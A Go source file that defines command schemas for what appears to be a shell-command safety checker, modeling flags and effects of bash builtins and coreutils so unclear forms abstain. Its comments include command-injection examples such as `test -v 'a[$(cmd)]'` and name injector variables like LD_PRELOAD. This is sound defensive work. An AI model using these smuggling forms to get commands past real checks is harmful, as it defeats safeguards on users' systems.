// this command can never make dangerous: echo has no path/net/env effect at
// all, so there is no unmodeled behavior an unknown flag could unlock.
var echoSchema = CommandSchema{
	Name:       "echo",
	Provenance: "bash 5.3.9 builtin echo, help echo",
	Flags: map[string]FlagSpec{
		"-n": inert, "-e": inert, "-E": inert,
	},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutContent,
	UnknownFlag: UnknownFlagInert,
}

// printfSchema: no flags are modeled at all — per the brief, `-v var` (the
// bash-builtin form that redirects output into a shell variable instead of
// stdout, a real behavior change) is deliberately left OUT of Flags so it
// hits the generic unknown-flag Insufficient path and abstains, rather than
// being silently treated as inert. All positionals (the format string and
// its arguments) are Literal. Provenance: bash 5.3.9 builtin printf, `help
// printf`; GNU coreutils' printf accepts the same core positional shape.
var printfSchema = CommandSchema{
	Name:        "printf",
	Provenance:  "bash 5.3.9 builtin printf, help printf",
	Flags:       map[string]FlagSpec{},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutContent,
	UnknownFlag: UnknownFlagInsufficient,
}

// trueSchema/falseSchema: both unconditionally ignore every argument (GNU
// coreutils and the bash builtins alike) — no flag or positional can ever
// change their behavior, so UnknownFlagInert plus an all-Literal Positionals
// spec is not a relaxation, it is an ACCURATE model: every possible
// invocation has the same zero effects. A consequence, noted rather than
// worked around: neither schema has ANY path to Abstain (nothing here ever
// calls fail()), so their golden coverage is Approve-only by design, not a
// coverage gap.
var trueSchema = CommandSchema{
	Name:        "true",
	Provenance:  "true (GNU coreutils) 9.11 / bash 5.3.9 builtin true — ignores all arguments unconditionally",
	Flags:       map[string]FlagSpec{},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutNone,
	UnknownFlag: UnknownFlagInert,
}

var falseSchema = CommandSchema{
	Name:        "false",
	Provenance:  "false (GNU coreutils) 9.11 / bash 5.3.9 builtin false — ignores all arguments unconditionally",
	Flags:       map[string]FlagSpec{},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutNone,
	UnknownFlag: UnknownFlagInert,
}

// testSchema (also registered as "["): the operator vocabulary is modeled as
// inert flags (pg2-dbrsg; before it, NO operator was modeled, so every
// `[ -z "$x" ]`, `[ -d "$p" ]` and `[ "$n" -gt 3 ]` hit the generic
// unknown-flag path and abstained — the commonest guard in the shell a skill
// instructs). Each modeled operator is a pure query: the unary file tests
// (-a -b -c -d -e -f -g -h -k -L -N -O -G -p -r -s -S -t -u -w -x) only
// stat/access their operand and never read content; -z/-n test string
// length; -eq -ne -lt -le -gt -ge compare integers (bash's `test`/`[` builtin
// parses them as integers — `[ 'a[$(cmd)]' -eq 1 ]` is "integer expression
// expected", it does NOT evaluate arithmetic the way `[[ ]]` does); -nt -ot
// -ef compare file metadata; -o is either the OR connective or the
// shell-option query. The operands stay Literal, so a path operand is never
// read as a path effect.
//
// DELIBERATELY ABSENT, so they still abstain: `-v` and `-R`. Both take a
// VARIABLE NAME that may carry an array subscript, and a subscript is an
// arithmetic expression: `test -v 'a[$(cmd)]'` runs cmd. (`[[ ]]` is not this
// schema at all — cmdparse reduces it to a DataTest leaf, which stays
// unmodeled for the same reason.)
//
// UnknownFlagInsufficient stays the default: a token that looks like an
// operator but is not in the list is not guessed at. Registered a second time
// as "[" via renamed(), mirroring sh's registration alongside bash.
var testSchema = CommandSchema{
	Name:       "test",
	Provenance: "test (GNU coreutils) 9.11 / bash 5.3.9 builtin test — every operator is a pure comparison, no filesystem mutation or content read",
	Flags: map[string]FlagSpec{
		"-a": inert, "-b": inert, "-c": inert, "-d": inert, "-e": inert,
		"-f": inert, "-g": inert, "-h": inert, "-k": inert, "-L": inert,
		"-N": inert, "-O": inert, "-G": inert, "-p": inert, "-r": inert,
		"-s": inert, "-S": inert, "-t": inert, "-u": inert, "-w": inert,
		"-x": inert, "-z": inert, "-n": inert, "-o": inert,
		"-eq": inert, "-ne": inert, "-lt": inert, "-le": inert,
		"-gt": inert, "-ge": inert,
		"-nt": inert, "-ot": inert, "-ef": inert,
	},
	// LiveOperandNextToOperator (pg2-5ctay): a live operand beside a literal
	// operator (`-z "$X"`, `"$n" -gt 1`, `"$a" != "$b"`) is that operator's
	// operand; two adjacent expansions could still form the unmodeled
	// `-v NAME[$(cmd)]`, so those abstain like any other live positional.
	Positionals: PositionalSpec{Rest: Literal, LiveOperandNextToOperator: true},
	Stdin:       StdinNever,
	Stdout:      StdoutNone,
}

// pwdSchema (pg2-dbrsg): the bash builtin that prints the working directory.
// Its output is path METADATA, not file content, so `D=$(pwd)` captures no
// content (StdoutMetadata: the content-flow policy does not treat it as a
// source). -L/-P are the only options. Registered under the name the builtin
// shadows; the on-PATH /bin/pwd takes the same two flags.
var pwdSchema = CommandSchema{
	Name:         "pwd",
	Provenance:   "bash 5.3.9 builtin pwd, help pwd",
	Flags:        map[string]FlagSpec{"-L": inert, "-P": inert},
	Positionals:  PositionalSpec{Rest: Literal},
	Stdin:        StdinNever,
	Stdout:       StdoutMetadata,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// readSchema (pg2-dbrsg): the bash builtin that reads one line of STDIN into
// shell variables. It touches no file itself (the input arrives on stdin, so
// `read X < f` is judged as the redirection it is), and its only effect is
// writing the variables it names — each bare NAME operand is an EffectEnv SET
// (the EnvAssign role), so EnvAssignment refuses `read PATH`/`read HOME`/an
// injector name exactly as it refuses `PATH=...`. `-a NAME` names an array
// the same way. -p/-n/-N/-t/-d/-i take one inert value. `-u FD` (read from
// an already-open descriptor, i.e. content from somewhere this model cannot
// see) is deliberately NOT modeled and abstains.
var readSchema = CommandSchema{
	Name:       "read",
	Provenance: "bash 5.3.9 builtin read, help read",
	Flags: map[string]FlagSpec{
		"-r": inert, "-s": inert, "-e": inert,
		"-p": literal1, "-n": literal1, "-N": literal1, "-t": literal1,
		"-d": literal1, "-i": literal1,
		"-a": {Arity: ArityOne, Operand: EnvAssign},
	},
	Positionals:  PositionalSpec{Rest: EnvAssign},
	Stdin:        StdinAlways,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// shiftSchema (pg2-dbrsg): `shift [n]` drops positional parameters — pure
// shell state, no flags, the only operand a count.
var shiftSchema = CommandSchema{
	Name:        "shift",
	Provenance:  "bash 5.3.9 builtin shift, help shift",
	Flags:       map[string]FlagSpec{},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutNone,
	UnknownFlag: UnknownFlagInsufficient,
}

// exitSchema (pg2-dbrsg): `exit [n]` ends the shell the command runs in with
// status n — it does no I/O and changes nothing outside that shell. Like
// true/false its argument cannot unlock any behavior (`exit -1` is a status,
// not an option), so UnknownFlagInert is an accurate model, not a relaxation.
var exitSchema = CommandSchema{
	Name:        "exit",
	Provenance:  "bash 5.3.9 builtin exit, help exit",
	Flags:       map[string]FlagSpec{},
	Positionals: PositionalSpec{Rest: Literal},
	Stdin:       StdinNever,
	Stdout:      StdoutNone,
	UnknownFlag: UnknownFlagInert,
}

// lsSchema: PathRead is METADATA (a directory listing), not content —
// Stdout is StdoutMetadata to match. An implicit PathRead of "." fires only
// when no positional was given (ls's own default). Flags verified against
// this host's `ls --help`.
var lsSchema = CommandSchema{
	Name:       "ls",
	Provenance: "ls (GNU coreutils) 9.11, ls --help",
	Flags: map[string]FlagSpec{
		"-l": inert,
		"-a": inert, "--all": inert,
		"-A": inert, "--almost-all": inert,
		"-h": inert, "--human-readable": inert,
		"-R": inert, "--recursive": inert,
		"-t": inert,
		"-r": inert, "--reverse": inert,
		"-S": inert,
		"-1": inert,
		"-d": inert, "--directory": inert,
		"-F": inert, "--classify": literalOpt,
		"-G": inert, "--no-group": inert,
		"--color": literalOpt,
		// tc-monxg: display-format selector / usage text; neither touches paths.
		"--time-style": literal1, "--help": inert,
	},
	Positionals: PositionalSpec{Rest: PathStat},
	ImplicitEffects: []ImplicitEffect{
		{Role: PathStat, Target: ".", WhenNoPositionals: true},
	},
	Stdin:        StdinNever,
	Stdout:       StdoutMetadata,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// wcSchema: every flag just selects which COUNT to print — none change what
// is read. Flags verified against this host's `wc --help`.
var wcSchema = CommandSchema{
	Name:       "wc",
	Provenance: "wc (GNU coreutils) 9.11, wc --help",
	Flags: map[string]FlagSpec{
		"-l": inert, "--lines": inert,
		"-w": inert, "--words": inert,
		"-c": inert, "--bytes": inert,
		"-m": inert, "--chars": inert,
		"-L": inert, "--max-line-length": inert,
	},
	Positionals:  PositionalSpec{Rest: PathRead, StdinToken: "-"},
	Stdin:        StdinWhenNoPathOperands,
	Stdout:       StdoutMetadata,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// sortSchema: `-o FILE`/`--output=FILE` truncates and rewrites a file (it
// may even be the SAME file as an input operand — sort reads it fully
// before writing); every other modeled flag only changes ORDERING. Flags
// verified against this host's `sort --help`.
var sortSchema = CommandSchema{
	Name:       "sort",
	Provenance: "sort (GNU coreutils) 9.11, sort --help",
	Flags: map[string]FlagSpec{
		"-r": inert, "--reverse": inert,
		"-n": inert, "--numeric-sort": inert,
		"-u": inert, "--unique": inert,
		"-f": inert, "--ignore-case": inert,
		"-k": literal1, "--key": literal1,
		"-t": literal1, "--field-separator": literal1,
		"-s": inert, "--stable": inert,
		"-h": inert, "--human-numeric-sort": inert,
		"-V": inert, "--version-sort": inert,
		"-z": inert, "--zero-terminated": inert,
		"-o": {Arity: ArityOne, Operand: PathTruncate}, "--output": {Arity: ArityOne, Operand: PathTruncate},
	},
	Positionals:  PositionalSpec{Rest: PathRead, StdinToken: "-"},
	Stdin:        StdinWhenNoPathOperands,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// tailSchema: `-f`/`-F`/`--follow` just keeps reading the same file(s) as
// they grow; `--pid` is the one glued value spelling worth modeling
// (literal). Flags verified against this host's `tail --help`.
// pg2-cjfpy.2 / tc-kf5m0: the legacy `-NUM` line count (`tail -1`, `tail -100`)
// is the schema-level NumericCount form, the same inert count `-n NUM` is.
// (It was once enumerated as "-1".."-9" only; multi-digit counts abstained.)
// makes it insufficient (abstain), the fail-closed direction.
var tailSchema = CommandSchema{
	Name:       "tail",
	Provenance: "tail (GNU coreutils) 9.11, tail --help",
	Flags: map[string]FlagSpec{
		"-n": literal1, "--lines": literal1,
		"-c": literal1, "--bytes": literal1,
		"-f": inert, "-F": inert, "--follow": literalOpt,
		"--pid": literal1,
		"-q":    inert, "--quiet": inert, "--silent": inert,
		"-v": inert, "--verbose": inert,
		"-z": inert, "--zero-terminated": inert,
	},
	Positionals:  PositionalSpec{Rest: PathRead, StdinToken: "-"},
	Stdin:        StdinWhenNoPathOperands,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
	// tc-kf5m0: any `tail -NUM` count (supersedes the old -1..-9 enumeration).
	NumericCount: true,
}

// grepSchema: this host's `grep` is ugrep (a GNU-grep-compatible CLI,
// verified spelling-by-spelling against `grep --help`), not GNU grep itself
// — Provenance says so honestly. The pattern is a Leading Literal positional
// skipped by -e/--regexp/-f/--file (mirroring sedSchema's program-operand
// shape); the rest are PathRead. `-f`/`--file` reads a PATTERNS file
// (PathRead — a real read, not a data flag). The implicit recursive-from-"."
// read fires under -r/-R AND when zero positionals resolved to the REST
// (FILE) role — WhenNoRestPositionals, which does not count the Leading
// pattern slot — so `grep -r TODO` and `grep -r -e TODO` both read "."
// (and neither reads stdin: the implicit read stands in for the missing
// FILE operands, see emitImplicit), while `grep -r TODO README.md` reads
// README.md only. Before tc-q9ak item 2 this used WhenNoPositionals and the
// bare-positional spelling under-reported as a stdin read.
var grepSchema = CommandSchema{
	Name:       "grep",
	Provenance: "ugrep 7.8.4 (GNU-grep-compatible CLI), grep --help",
	Flags: map[string]FlagSpec{
		"-i": inert, "--ignore-case": inert,
		"-v": inert, "--invert-match": inert,
		"-n": inert, "--line-number": inert,
		"-c": inert, "--count": inert,
		"-l": inert, "--files-with-matches": inert,
		"-L": inert, "--files-without-match": inert,
		"-h": inert, "--no-filename": inert,
		"-H": inert, "--with-filename": inert,
		"-o": inert, "--only-matching": inert,
		"-q": inert, "--quiet": inert, "--silent": inert,
		"-s": inert, "--no-messages": inert,
		"-w": inert, "--word-regexp": inert,
		"-x": inert, "--line-regexp": inert,
		"-E": inert, "--extended-regexp": inert,
		"-F": inert, "--fixed-strings": inert,
		"-G": inert, "--basic-regexp": inert,
		"-P": inert, "--perl-regexp": inert,
		"-r": inert, "--recursive": inert,
		"-R": inert, "--dereference-recursive": inert,
		"-a": inert, "--text": inert,
		"-I": inert, "--ignore-binary": inert,
		"-z": inert, "--decompress": inert,
		"--color": literalOpt, "--colour": literalOpt,
		"-A": literal1, "--after-context": literal1,
		"-B": literal1, "--before-context": literal1,
		"-C": literal1, "--context": literal1,
		"-m": literal1, "--min-count": literal1, "--max-count": literal1,
		"--include": literal1, "--exclude": literal1, "--exclude-dir": literal1,
		"-e": literal1, "--regexp": literal1,
		"-f": {Arity: ArityOne, Operand: PathRead}, "--file": {Arity: ArityOne, Operand: PathRead},
	},
	Positionals: PositionalSpec{
		Leading:               []OperandRole{Literal},
		LeadingSkippedByFlags: []string{"-e", "--regexp", "-f", "--file"},
		Rest:                  PathRead,
	},
	ImplicitEffects: []ImplicitEffect{
		{Role: PathRead, Target: ".", WhenNoRestPositionals: true, WhenFlags: []string{"-r", "-R", "--recursive", "--dereference-recursive"}},
	},
	Stdin:        StdinWhenNoPathOperands,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// mkdirSchema: `-m MODE` is a permission bits string, inert to the effect
// model. Flags verified against this host's `mkdir --help`.
var mkdirSchema = CommandSchema{
	Name:       "mkdir",
	Provenance: "mkdir (GNU coreutils) 9.11, mkdir --help",
	Flags: map[string]FlagSpec{
		"-p": inert, "--parents": inert,
		"-v": inert, "--verbose": inert,
		"-m": literal1, "--mode": literal1,
	},
	Positionals:  PositionalSpec{Rest: PathCreate},
	Stdin:        StdinNever,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// exportSchema: each positional is an env assignment (KindEnvAssign) — a
// `NAME=VALUE` token, or a bare `NAME` marking an already-set shell variable
// exported. `-p` (list) is modeled inert.
//
// `-n` (unexport) is deliberately ABSENT from Flags, unlike `-p`. It used to
// be modeled inert too, with its positional routed through the same
// EnvAssign role as a plain `export NAME=VALUE` — the schema's own comment
// called that harmless because nothing judged EffectEnv. That stopped being
// true once slice 3f's EnvAssignment policy started judging every
// EffectEnv: `-n`'s real effect is UNexporting NAME, the opposite of
// setting it, so routing it through EnvAssign would judge
// `export -n LD_PRELOAD` as if it SET LD_PRELOAD and wrongly Forbid it.
// Unexporting is rare enough that a dedicated Unset env-effect is not worth
// adding for this spike; leaving `-n` out of Flags instead sends it through
// the generic unknown-flag path (UnknownFlagInsufficient below), so it
// Abstains rather than being mischaracterized. `-f` (refer to shell
// FUNCTIONS, not variables — a materially different form) is absent for the
// same generic-unknown-flag reason. Verified against this host's
// `help export`.
var exportSchema = CommandSchema{
	Name:       "export",
	Provenance: "bash 5.3.9 builtin export, help export",
	Flags: map[string]FlagSpec{
		"-p": inert,
	},
	Positionals:  PositionalSpec{Rest: EnvAssign},
	Stdin:        StdinNever,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}
